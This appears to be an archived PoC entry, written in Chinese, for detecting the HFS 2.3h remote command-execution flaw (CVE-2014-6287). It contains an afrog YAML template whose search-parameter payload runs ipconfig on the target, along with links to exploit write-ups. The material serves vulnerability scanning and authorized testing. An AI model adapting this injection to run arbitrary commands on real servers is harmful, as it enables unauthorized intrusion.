---
title: 'hfs-rce-cmd-exec: HFS 2.3h 命令执行漏洞检测'
cve: ''
severity: 高危
type: ''
vendor: ''
product: HFS 2.3h
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/fingerprinting/hfs-rce-cmd-exec.yaml
biupoc_url: https://poc.biu.life/ti/yvwaV5rz-_GkjaMacq4GCY2PQCgGqfDccVic2Snmp5Z3FSwv6xw_GWMSFf3py9KPFohPgZ4uNPaO0eIt9wbrKv3XXpxQcpT-e7OTXcHQ
references:
- https://www.exploit-db.com/exploits/34668
- https://github.com/JoaZ94/rejjeto_hfs-rce-exploit-cve-2014-6287
- https://www.rapid7.com/db/modules/exploit/windows/http/rejetto_hfs_exec/
- https://www.vicarius.io/vsociety/posts/unauthenticated-rce-flaw-in-rejetto-http-file-server-cve-2024-23692-exploit
- https://www.exploit-db.com/exploits/49584
- https://vuldb.com/vuln/266764
- https://www.vicarius.io/vsociety/vulnerabilities/cve-2024-23692
- https://vigneshwarks.medium.com/rejetto-hfs-2-3-x-rce-exploit-7e22f2e75618
- https://detection.fyi/sigmahq/sigma/emerging-threats/2014/exploits/cve-2014-6287/web_cve_2014_6287_hfs_rce/
---

# hfs-rce-cmd-exec: HFS 2.3h 命令执行漏洞检测

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yvwaV5rz-_GkjaMacq4GCY2PQCgGqfDccVic2Snmp5Z3FSwv6xw_GWMSFf3py9KPFohPgZ4uNPaO0eIt9wbrKv3XXpxQcpT-e7OTXcHQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：HFS 2.3h
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

检测 HttpFileServer (HFS) v2.3h 存在命令执行漏洞，允许远程攻击者通过构造特定 search 参数执行系统命令。

## PoC

```yaml
id: hfs-rce-cmd-exec

info:
  name: HFS 2.3h 命令执行漏洞检测
  author: chatgpt
  severity: critical
  description: |-
    检测 HttpFileServer (HFS) v2.3h 存在命令执行漏洞，允许远程攻击者通过构造特定 search 参数执行系统命令。
  reference:
    - https://www.exploit-db.com/exploits/34668
    - https://nvd.nist.gov/vuln/detail/CVE-2014-6287
  tags: rce,hfs,cve,cve2014,windows
  created: 2023/06/17

rules:
  r0:
    request:
      method: GET
      path: "/?search=%25xxx%25url%25:%password%}{.exec|ipconfig|timeout=5|out=abc.}RESULT:{.^abc.}"
    expression: response.status == 200 && response.body.bcontains(b"Windows IP")
expression: r0()
```

独立文件：[`pocs/2025/2025_hfs-rce-cmd-exec-hfs-2-3h-命令执行漏洞检测.yaml`](../../pocs/2025/2025_hfs-rce-cmd-exec-hfs-2-3h-命令执行漏洞检测.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/fingerprinting/hfs-rce-cmd-exec.yaml
- https://www.exploit-db.com/exploits/34668
- https://github.com/JoaZ94/rejjeto_hfs-rce-exploit-cve-2014-6287
- https://www.rapid7.com/db/modules/exploit/windows/http/rejetto_hfs_exec/
- https://www.vicarius.io/vsociety/posts/unauthenticated-rce-flaw-in-rejetto-http-file-server-cve-2024-23692-exploit
- https://www.exploit-db.com/exploits/49584
- https://vuldb.com/vuln/266764
- https://www.vicarius.io/vsociety/vulnerabilities/cve-2024-23692
- https://vigneshwarks.medium.com/rejetto-hfs-2-3-x-rce-exploit-7e22f2e75618
- https://detection.fyi/sigmahq/sigma/emerging-threats/2014/exploits/cve-2014-6287/web_cve_2014_6287_hfs_rce/
